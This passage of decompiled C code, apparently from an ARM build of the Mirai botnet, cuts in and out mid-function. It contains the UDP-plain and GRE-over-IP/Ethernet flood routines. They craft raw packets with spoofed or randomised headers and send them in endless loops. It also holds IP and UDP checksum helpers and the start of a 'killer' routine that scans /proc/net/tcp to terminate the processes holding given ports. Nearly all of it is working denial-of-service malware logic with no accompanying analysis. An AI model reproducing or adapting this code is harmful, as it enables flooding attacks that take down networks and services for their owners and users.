  if (local_2c == *DAT_000168c4) {
    return;
  }
  __stack_chk_fail();
}

// Function: attack_udp_plain @ 000168c8

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  ushort uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  void *pvVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int *piVar11;
  size_t sVar12;
  undefined4 *puVar13;
  undefined4 *local_58;
  ushort local_54;
  sockaddr local_3c;
  int local_2c;
  
  local_2c = *DAT_00016b5c;
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  local_3c.sa_family = 0;
  local_3c.sa_data[0] = '\0';
  local_3c.sa_data[1] = '\0';
  local_3c.sa_data[2] = '\0';
  local_3c.sa_data[3] = '\0';
  local_3c.sa_data[4] = '\0';
  local_3c.sa_data[5] = '\0';
  local_3c.sa_data[6] = '\0';
  local_3c.sa_data[7] = '\0';
  local_3c.sa_data[8] = '\0';
  local_3c.sa_data[9] = '\0';
  local_3c.sa_data[10] = '\0';
  local_3c.sa_data[0xb] = '\0';
  local_3c.sa_data[0xc] = '\0';
  local_3c.sa_data[0xd] = '\0';
  if (uVar3 == 0xffff) {
    local_54 = rand_next();
  }
  else {
    local_54 = uVar3 << 8 | uVar3 >> 8;
  }
  if (param_1 != 0) {
    piVar11 = (int *)((int)pvVar5 + -4);
    puVar13 = (undefined4 *)((int)pvVar4 + -4);
    sVar12 = 0;
    do {
      pvVar7 = calloc(0xffff,1);
      puVar13 = puVar13 + 1;
      *puVar13 = pvVar7;
      uVar3 = uVar2 << 8 | uVar2 >> 8;
      if (uVar2 == 0xffff) {
        uVar3 = rand_next();
      }
      *(ushort *)param_2->sa_data = uVar3;
      iVar8 = socket(2,2,0x11);
      piVar11 = piVar11 + 1;
      *piVar11 = iVar8;
      if (iVar8 == -1) {
        if (local_2c == *DAT_00016b5c) {
          return;
        }
        __stack_chk_fail();
      }
      local_3c.sa_data._0_2_ = local_54;
      local_3c.sa_family = 2;
      local_3c.sa_data[2] = '\0';
      local_3c.sa_data[3] = '\0';
      local_3c.sa_data[4] = '\0';
      local_3c.sa_data[5] = '\0';
      bind(iVar8,&local_3c,0x10);
      if ((byte)param_2[1].sa_data[2] < 0x20) {
        uVar10._0_2_ = param_2[1].sa_family;
        uVar10._2_1_ = param_2[1].sa_data[0];
        uVar10._3_1_ = param_2[1].sa_data[1];
        uVar9 = rand_next();
        uVar9 = (uVar10 << 0x18 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                uVar10 >> 0x18) + (uVar9 >> param_2[1].sa_data[2]);
        *(uint *)(param_2->sa_data + 2) =
             uVar9 * 0x1000000 | (uVar9 >> 8 & 0xff) << 0x10 | (uVar9 >> 0x10 & 0xff) << 8 |
             uVar9 >> 0x18;
      }
      sVar12 = sVar12 + 1;
      connect(iVar8,param_2,0x10);
      param_2 = (sockaddr *)(param_2[1].sa_data + 6);
    } while (sVar12 != param_1);
  }
  local_58 = (undefined4 *)((int)pvVar4 + -4);
  uVar6 = uVar6 & 0xffff;
  while (cVar1 != '\0') {
    iVar8 = 0;
    piVar11 = (int *)((int)pvVar5 + -4);
    puVar13 = local_58;
    do {
      puVar13 = puVar13 + 1;
      pvVar4 = (void *)*puVar13;
      iVar8 = iVar8 + 1;
      rand_str(pvVar4,uVar6);
      piVar11 = piVar11 + 1;
      send(*piVar11,pvVar4,uVar6,0x4000);
    } while (iVar8 < (int)param_1);
  }
  do {
    iVar8 = 0;
    piVar11 = (int *)((int)pvVar5 + -4);
    puVar13 = local_58;
    do {
      puVar13 = puVar13 + 1;
      piVar11 = piVar11 + 1;
      iVar8 = iVar8 + 1;
      send(*piVar11,(void *)*puVar13,uVar6,0x4000);
    } while (iVar8 < (int)param_1);
  } while( true );
}

// Function: attack_gre_ip @ 00016b60

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  int __fd;
  int iVar15;
  undefined1 *puVar16;
  undefined4 uVar17;
  sockaddr *__addr;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  void *__buf;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000172e8;
  pvVar9 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar14 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_30 = 1;
    iVar15 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar15 != -1) {
      uVar19 = uVar10 & 0xffff;
      uVar20 = uVar11 & 0xffff;
      uVar21 = uVar12 & 0xffff;
      local_30 = 0;
      if (param_1 != 0) {
        uVar18 = uVar13 & 0xffff;
        uVar22 = (uVar18 + 0x34 & 0xff) << 8 | uVar18 + 0x34 >> 8 & 0xff;
        uVar23 = (uVar18 + 0x1c & 0xff) << 8 | uVar18 + 0x1c >> 8 & 0xff;
        uVar1 = (ushort)((uVar18 + 8 & 0xff) << 8) | (ushort)(uVar18 + 8 >> 8) & 0xff;
        uVar11 = (uVar11 & 0xff) << 8 | uVar20 >> 8;
        uVar18 = (~uVar19 & 0xff) << 8 | ~uVar19 >> 8 & 0xff;
        uVar10 = (uVar10 & 0xff) << 8 | uVar19 >> 8;
        uVar25 = uVar22 | uVar10 << 0x10;
        uVar24 = uVar23 | uVar18 << 0x10;
        uVar12 = (uVar12 & 0xff) << 8 | uVar21 >> 8;
        uVar26 = uVar11 | uVar12 << 0x10;
        if (cVar4 == '\0') {
          if (cVar6 == '\0') {
            do {
              iVar15 = local_30;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x1a) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x18] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x19] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 8;
              puVar16[0x20] = uVar3;
              puVar16[0x21] = 0x11;
              iVar15 = rand_next();
              *(ushort *)(puVar16 + 0x30) = uVar1;
              *(int *)(puVar16 + 0x28) = 0x3ff - iVar15;
              *(uint *)(puVar16 + 0x2c) = uVar26;
              local_30 = local_30 + 1;
              *(int *)(puVar16 + 0x24) = iVar15;
            } while (local_30 < (int)param_1);
          }
          else {
            do {
              iVar15 = local_30;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x1a) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x18] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x19] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 8;
              puVar16[0x20] = uVar3;
              puVar16[0x21] = 0x11;
              uVar17 = rand_next();
              *(ushort *)(puVar16 + 0x30) = uVar1;
              local_30 = local_30 + 1;
              *(undefined4 *)(puVar16 + 0x24) = uVar17;
              *(uint *)(puVar16 + 0x2c) = uVar26;
              *(undefined4 *)(puVar16 + 0x28) = *(undefined4 *)(puVar16 + 0x10);
            } while (local_30 < (int)param_1);
          }
        }
        else if (cVar6 == '\0') {
          do {
            iVar15 = local_30;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *(int *)(puVar16 + 0xc) = iVar14;
            puVar16[1] = uVar2;
            *(uint *)(puVar16 + 2) = uVar25;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            *puVar16 = 0x45;
            puVar16[0x18] = 0x45;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x1e) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x19] = uVar2;
            *(undefined2 *)(puVar16 + 0x16) = 8;
            *(uint *)(puVar16 + 0x1a) = uVar24;
            puVar16[0x21] = 0x11;
            puVar16[0x20] = uVar3;
            iVar15 = rand_next();
            *(int *)(puVar16 + 0x28) = 0x3ff - iVar15;
            *(ushort *)(puVar16 + 0x30) = uVar1;
            local_30 = local_30 + 1;
            *(uint *)(puVar16 + 0x2c) = uVar26;
            *(int *)(puVar16 + 0x24) = iVar15;
          } while (local_30 < (int)param_1);
        }
        else {
          do {
            iVar15 = local_30;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *puVar16 = 0x45;
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(short *)(puVar16 + 2) = (short)uVar22;
            *(short *)(puVar16 + 4) = (short)uVar10;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(int *)(puVar16 + 0xc) = iVar14;
            *(short *)(puVar16 + 0x1a) = (short)uVar23;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            puVar16[1] = uVar2;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x1e) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x18] = 0x45;
            *(undefined2 *)(puVar16 + 0x16) = 8;
            puVar16[0x19] = uVar2;
            puVar16[0x21] = 0x11;
            *(short *)(puVar16 + 0x1c) = (short)uVar18;
            puVar16[0x20] = uVar3;
            uVar17 = rand_next();
            *(short *)(puVar16 + 0x2c) = (short)uVar11;
            local_30 = local_30 + 1;
            *(ushort *)(puVar16 + 0x30) = uVar1;
            *(undefined4 *)(puVar16 + 0x24) = uVar17;
            *(short *)(puVar16 + 0x2e) = (short)uVar12;
            *(undefined4 *)(puVar16 + 0x28) = *(undefined4 *)(puVar16 + 0x10);
          } while (local_30 < (int)param_1);
        }
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar15 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar9 + local_30 * 4);
          if (*(byte *)(iVar15 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar15 + 0x10);
            uVar10 = rand_next();
            uVar10 = (uVar11 << 0x18 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                     uVar11 >> 0x18) + (uVar10 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar10 * 0x1000000 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                 uVar10 >> 0x18;
            if (iVar14 != -1) goto LAB_00016ecc;
LAB_00016fe4:
            uVar17 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar17;
            if (uVar19 != 0xffff) goto LAB_00016ed8;
LAB_00016ff8:
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x1c) = 999 - sVar8;
            if (uVar20 != 0xffff) goto LAB_00016ee4;
LAB_0001701c:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar7;
            if (uVar21 != 0xffff) goto LAB_00016ef0;
LAB_00017030:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar7;
            if (cVar6 != '\0') {
              uVar17 = *(undefined4 *)((int)__buf + 0x10);
              goto LAB_00016f00;
            }
LAB_00017048:
            uVar17 = rand_next();
            *(undefined4 *)((int)__buf + 0x28) = uVar17;
          }
          else {
            if (iVar14 == -1) goto LAB_00016fe4;
LAB_00016ecc:
            if (uVar19 == 0xffff) goto LAB_00016ff8;
LAB_00016ed8:
            if (uVar20 == 0xffff) goto LAB_0001701c;
LAB_00016ee4:
            if (uVar21 == 0xffff) goto LAB_00017030;
LAB_00016ef0:
            if (cVar6 == '\0') goto LAB_00017048;
            uVar17 = *(undefined4 *)((int)__buf + 0x10);
LAB_00016f00:
            *(undefined4 *)((int)__buf + 0x28) = uVar17;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x34,uVar13);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar7 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar7;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar7 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),uVar13 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar7;
          __addr = (sockaddr *)(param_2 + local_30 * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_30 * 0x18) = 2;
          sendto(__fd,__buf,uVar13 + 0x34,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c != *DAT_000172e8) {
    __stack_chk_fail();
  }
  return;
}

// Function: attack_gre_eth @ 000172ec

void attack_gre_eth(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  int __fd;
  int iVar15;
  undefined1 *puVar16;
  undefined4 uVar17;
  sockaddr *__addr;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  void *__buf;
  uint uVar25;
  uint uVar26;
  int local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c;
  
  local_2c = *DAT_00017ae0;
  pvVar9 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar14 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c = 1;
    iVar15 = setsockopt(__fd,0,3,&local_3c,4);
    if (iVar15 != -1) {
      uVar19 = uVar10 & 0xffff;
      uVar20 = uVar11 & 0xffff;
      uVar21 = uVar12 & 0xffff;
      local_3c = 0;
      if (param_1 != 0) {
        uVar18 = uVar13 & 0xffff;
        uVar22 = (uVar18 + 0x42 & 0xff) << 8 | uVar18 + 0x42 >> 8 & 0xff;
        uVar23 = (uVar18 + 0x1c & 0xff) << 8 | uVar18 + 0x1c >> 8 & 0xff;
        uVar1 = (ushort)((uVar18 + 8 & 0xff) << 8) | (ushort)(uVar18 + 8 >> 8) & 0xff;
        uVar11 = (uVar11 & 0xff) << 8 | uVar20 >> 8;
        uVar18 = (~uVar19 & 0xff) << 8 | ~uVar19 >> 8 & 0xff;
        uVar10 = (uVar10 & 0xff) << 8 | uVar19 >> 8;
        uVar25 = uVar22 | uVar10 << 0x10;
        uVar24 = uVar23 | uVar18 << 0x10;
        uVar12 = (uVar12 & 0xff) << 8 | uVar21 >> 8;
        uVar26 = uVar11 | uVar12 << 0x10;
        if (cVar4 == '\0') {
          if (cVar6 == '\0') {
            do {
              iVar15 = local_3c;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x28) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x26] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x27] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 0x5865;
              puVar16[0x2e] = uVar3;
              *(undefined2 *)(puVar16 + 0x24) = 8;
              puVar16[0x2f] = 0x11;
              iVar15 = rand_next();
              *(ushort *)(puVar16 + 0x3e) = uVar1;
              *(int *)(puVar16 + 0x36) = 0x3ff - iVar15;
              *(uint *)(puVar16 + 0x3a) = uVar26;
              local_3c = local_3c + 1;
              *(int *)(puVar16 + 0x32) = iVar15;
            } while (local_3c < (int)param_1);
          }
          else {
            do {
              iVar15 = local_3c;
              puVar16 = (undefined1 *)calloc(0x5e6,4);
              *puVar16 = 0x45;
              *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
              *(int *)(puVar16 + 0xc) = iVar14;
              *(uint *)(puVar16 + 0x28) = uVar24;
              puVar16[1] = uVar2;
              *(uint *)(puVar16 + 2) = uVar25;
              puVar16[8] = uVar3;
              *(undefined4 *)(puVar16 + 0x10) = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
              puVar16[0x26] = 0x45;
              puVar16[9] = 0x2f;
              puVar16[0x27] = uVar2;
              *(undefined2 *)(puVar16 + 0x16) = 0x5865;
              puVar16[0x2e] = uVar3;
              *(undefined2 *)(puVar16 + 0x24) = 8;
              puVar16[0x2f] = 0x11;
              uVar17 = rand_next();
              *(ushort *)(puVar16 + 0x3e) = uVar1;
              local_3c = local_3c + 1;
              *(undefined4 *)(puVar16 + 0x32) = uVar17;
              *(uint *)(puVar16 + 0x3a) = uVar26;
              *(undefined4 *)(puVar16 + 0x36) = *(undefined4 *)(puVar16 + 0x10);
            } while (local_3c < (int)param_1);
          }
        }
        else if (cVar6 == '\0') {
          do {
            iVar15 = local_3c;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *(int *)(puVar16 + 0xc) = iVar14;
            puVar16[1] = uVar2;
            *(uint *)(puVar16 + 2) = uVar25;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            *puVar16 = 0x45;
            puVar16[0x26] = 0x45;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x2c) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x27] = uVar2;
            *(undefined2 *)(puVar16 + 0x16) = 0x5865;
            *(uint *)(puVar16 + 0x28) = uVar24;
            *(undefined2 *)(puVar16 + 0x24) = 8;
            puVar16[0x2e] = uVar3;
            puVar16[0x2f] = 0x11;
            iVar15 = rand_next();
            *(int *)(puVar16 + 0x36) = 0x3ff - iVar15;
            *(ushort *)(puVar16 + 0x3e) = uVar1;
            local_3c = local_3c + 1;
            *(uint *)(puVar16 + 0x3a) = uVar26;
            *(int *)(puVar16 + 0x32) = iVar15;
          } while (local_3c < (int)param_1);
        }
        else {
          do {
            iVar15 = local_3c;
            puVar16 = (undefined1 *)calloc(0x5e6,4);
            *puVar16 = 0x45;
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar16;
            *(short *)(puVar16 + 2) = (short)uVar22;
            *(short *)(puVar16 + 4) = (short)uVar10;
            uVar17 = *(undefined4 *)(iVar15 * 0x18 + param_2 + 0x10);
            *(int *)(puVar16 + 0xc) = iVar14;
            *(short *)(puVar16 + 0x28) = (short)uVar23;
            *(undefined4 *)(puVar16 + 0x10) = uVar17;
            puVar16[1] = uVar2;
            *(undefined2 *)(puVar16 + 6) = 0x40;
            *(undefined2 *)(puVar16 + 0x2c) = 0x40;
            puVar16[8] = uVar3;
            puVar16[9] = 0x2f;
            puVar16[0x26] = 0x45;
            *(undefined2 *)(puVar16 + 0x16) = 0x5865;
            puVar16[0x27] = uVar2;
            *(undefined2 *)(puVar16 + 0x24) = 8;
            *(short *)(puVar16 + 0x2a) = (short)uVar18;
            puVar16[0x2f] = 0x11;
            puVar16[0x2e] = uVar3;
            uVar17 = rand_next();
            *(short *)(puVar16 + 0x3a) = (short)uVar11;
            local_3c = local_3c + 1;
            *(ushort *)(puVar16 + 0x3e) = uVar1;
            *(undefined4 *)(puVar16 + 0x32) = uVar17;
            *(short *)(puVar16 + 0x3c) = (short)uVar12;
            *(undefined4 *)(puVar16 + 0x36) = *(undefined4 *)(puVar16 + 0x10);
          } while (local_3c < (int)param_1);
        }
      }
      do {
        do {
          local_3c = 0;
        } while (param_1 == 0);
        do {
          iVar15 = local_3c * 0x18 + param_2;
          __buf = *(void **)((int)pvVar9 + local_3c * 4);
          if (*(byte *)(iVar15 + 0x14) < 0x20) {
            uVar11 = *(uint *)(iVar15 + 0x10);
            uVar10 = rand_next();
            uVar10 = (uVar11 << 0x18 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                     uVar11 >> 0x18) + (uVar10 >> (uint)*(byte *)(local_3c * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar10 * 0x1000000 | (uVar10 >> 8 & 0xff) << 0x10 | (uVar10 >> 0x10 & 0xff) << 8 |
                 uVar10 >> 0x18;
            if (iVar14 == -1) goto LAB_000177d0;
LAB_00017660:
            if (uVar19 != 0xffff) goto LAB_0001766c;
LAB_000177e4:
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x2a) = 999 - sVar8;
            if (uVar20 == 0xffff) goto LAB_00017808;
LAB_00017678:
            if (uVar21 != 0xffff) goto LAB_00017684;
LAB_0001781c:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x3c) = uVar7;
            if (cVar6 == '\0') goto LAB_00017834;
            uVar17 = *(undefined4 *)((int)__buf + 0x10);
          }
          else {
            if (iVar14 != -1) goto LAB_00017660;
LAB_000177d0:
            uVar17 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar17;
            if (uVar19 == 0xffff) goto LAB_000177e4;
LAB_0001766c:
            if (uVar20 != 0xffff) goto LAB_00017678;
LAB_00017808:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x3a) = uVar7;
            if (uVar21 == 0xffff) goto LAB_0001781c;
LAB_00017684:
            if (cVar6 == '\0') {
LAB_00017834:
              uVar17 = rand_next();
            }
            else {
              uVar17 = *(undefined4 *)((int)__buf + 0x10);
            }
          }
          *(undefined4 *)((int)__buf + 0x36) = uVar17;
          local_38 = rand_next();
          local_34 = rand_next();
          local_30 = rand_next();
          util_memcpy((int)__buf + 0x18,&local_38,4);
          util_memcpy((int)__buf + 0x1e,&local_34,4);
          util_memcpy((int)__buf + 0x1c,&local_30,2);
          util_memcpy((int)__buf + 0x22,(int)&local_30 + 2,2);
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x42,uVar13);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x30) = 0;
          uVar7 = checksum_generic((int)__buf + 0x26,0x14);
          *(undefined2 *)((int)__buf + 0x30) = uVar7;
          *(undefined2 *)((int)__buf + 0x40) = 0;
          uVar7 = checksum_tcpudp((int)__buf + 0x26,(int)__buf + 0x3a,
                                  *(undefined2 *)((int)__buf + 0x3e),uVar13 + 8);
          *(undefined2 *)((int)__buf + 0x40) = uVar7;
          __addr = (sockaddr *)(param_2 + local_3c * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_3c * 0x18) = 2;
          sendto(__fd,__buf,uVar13 + 0x42,0x4000,__addr,0x10);
          local_3c = local_3c + 1;
        } while (local_3c < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_00017ae0) {
    return;
  }
  __stack_chk_fail();
}

// Function: checksum_generic @ 00017ae4

uint checksum_generic(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  ushort *puVar2;
  uint uVar3;
  
  if (param_2 < 2) {
    uVar3 = 0;
  }
  else {
    uVar3 = 0;
    puVar2 = (ushort *)((int)param_1 + (param_2 - 2 & 0xfffffffe) + 2);
    do {
      puVar1 = param_1 + 1;
      uVar3 = uVar3 + *param_1;
      param_1 = puVar1;
    } while (puVar1 != puVar2);
    param_2 = param_2 & 1;
    param_1 = puVar2;
  }
  if (param_2 == 1) {
    uVar3 = uVar3 + (byte)*param_1;
  }
  uVar3 = (uVar3 & 0xffff) + (uVar3 >> 0x10);
  return ~(uVar3 + (uVar3 >> 0x10)) & 0xffff;
}

// Function: checksum_tcpudp @ 00017b44

uint checksum_tcpudp(int param_1,ushort *param_2,int param_3,uint param_4)

{
  uint uVar1;
  ushort *puVar2;
  int iVar4;
  bool bVar5;
  ushort *puVar3;
  
  if ((int)param_4 < 2) {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    uVar1 = param_4 - 2 >> 1;
    puVar2 = param_2;
    do {
      puVar3 = puVar2 + 1;
      iVar4 = iVar4 + (uint)*puVar2;
      puVar2 = puVar3;
    } while (puVar3 != param_2 + uVar1 + 1);
    param_4 = (param_4 - 2) + uVar1 * -2;
    param_2 = param_2 + uVar1 + 1;
  }
  bVar5 = param_4 == 1;
  if (bVar5) {
    param_4 = (uint)(byte)*param_2;
  }
  if (bVar5) {
    iVar4 = iVar4 + param_4;
  }
  for (uVar1 = (*(uint *)(param_1 + 0xc) & 0xffff) + (*(uint *)(param_1 + 0xc) >> 0x10) + param_3 +
               (*(uint *)(param_1 + 0x10) >> 0x10) + (*(uint *)(param_1 + 0x10) & 0xffff) + iVar4 +
               (uint)*(byte *)(param_1 + 9) * 0x100; uVar1 >> 0x10 != 0;
      uVar1 = (uVar1 >> 0x10) + (uVar1 & 0xffff)) {
  }
  return ~uVar1 & 0xffff;
}

// Function: killer_kill @ 00017be0

void killer_kill(void)

{
  kill(killer_pid,9);
  return;
}

// Function: killer_kill_by_port @ 00017bf4

int killer_kill_by_port(uint param_1)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  char *pcVar7;
  DIR *__dirp;
  dirent *pdVar8;
  ssize_t sVar9;
  DIR *__dirp_00;
  __pid_t __pid;
  bool bVar10;
  int iVar11;
  uint uVar12;
  int iVar13;
  byte *pbVar14;
  undefined4 *local_2254;
  undefined4 local_2250;
  undefined4 local_224c;
  undefined4 local_2248;
  undefined4 local_2244;
  undefined2 local_2240;
  undefined2 local_223e;
  undefined1 local_223c;
  undefined4 local_2230;
  undefined1 local_222c [512];
  char local_202c [4096];
  char local_102c [4096];
  int local_2c;
  
  local_202c[0] = '\0';
  local_202c[1] = '\0';
  local_202c[2] = '\0';
  local_202c[3] = '\0';
  local_2c = *DAT_00018184;
  memset(local_202c + 4,0,0xffc);
  local_102c[0] = '\0';
  local_102c[1] = '\0';
  local_102c[2] = '\0';
  local_102c[3] = '\0';
  memset(local_102c + 4,0,0xffc);
  local_2230 = 0;
  memset(local_222c,0,0x1fd);
  local_2250 = 0;
  local_224c = 0;
  local_2248 = 0;
  local_2244 = 0;
  util_itoa((param_1 & 0xff) << 8 | param_1 >> 8 & 0xff,0x10,&local_2240);
  iVar4 = util_strlen(&local_2240);
  if (iVar4 == 2) {
    local_223c = 0;
    local_223e = local_2240;
    local_2240 = 0x3030;
  }
  table_unlock_val(6);
  table_unlock_val(7);
  table_unlock_val(9);
  iVar4 = open("/proc/net/tcp",0);
  if (iVar4 == -1) {
    iVar4 = 0;
  }
  else {
LAB_00017cec:
    do {
      do {
        do {
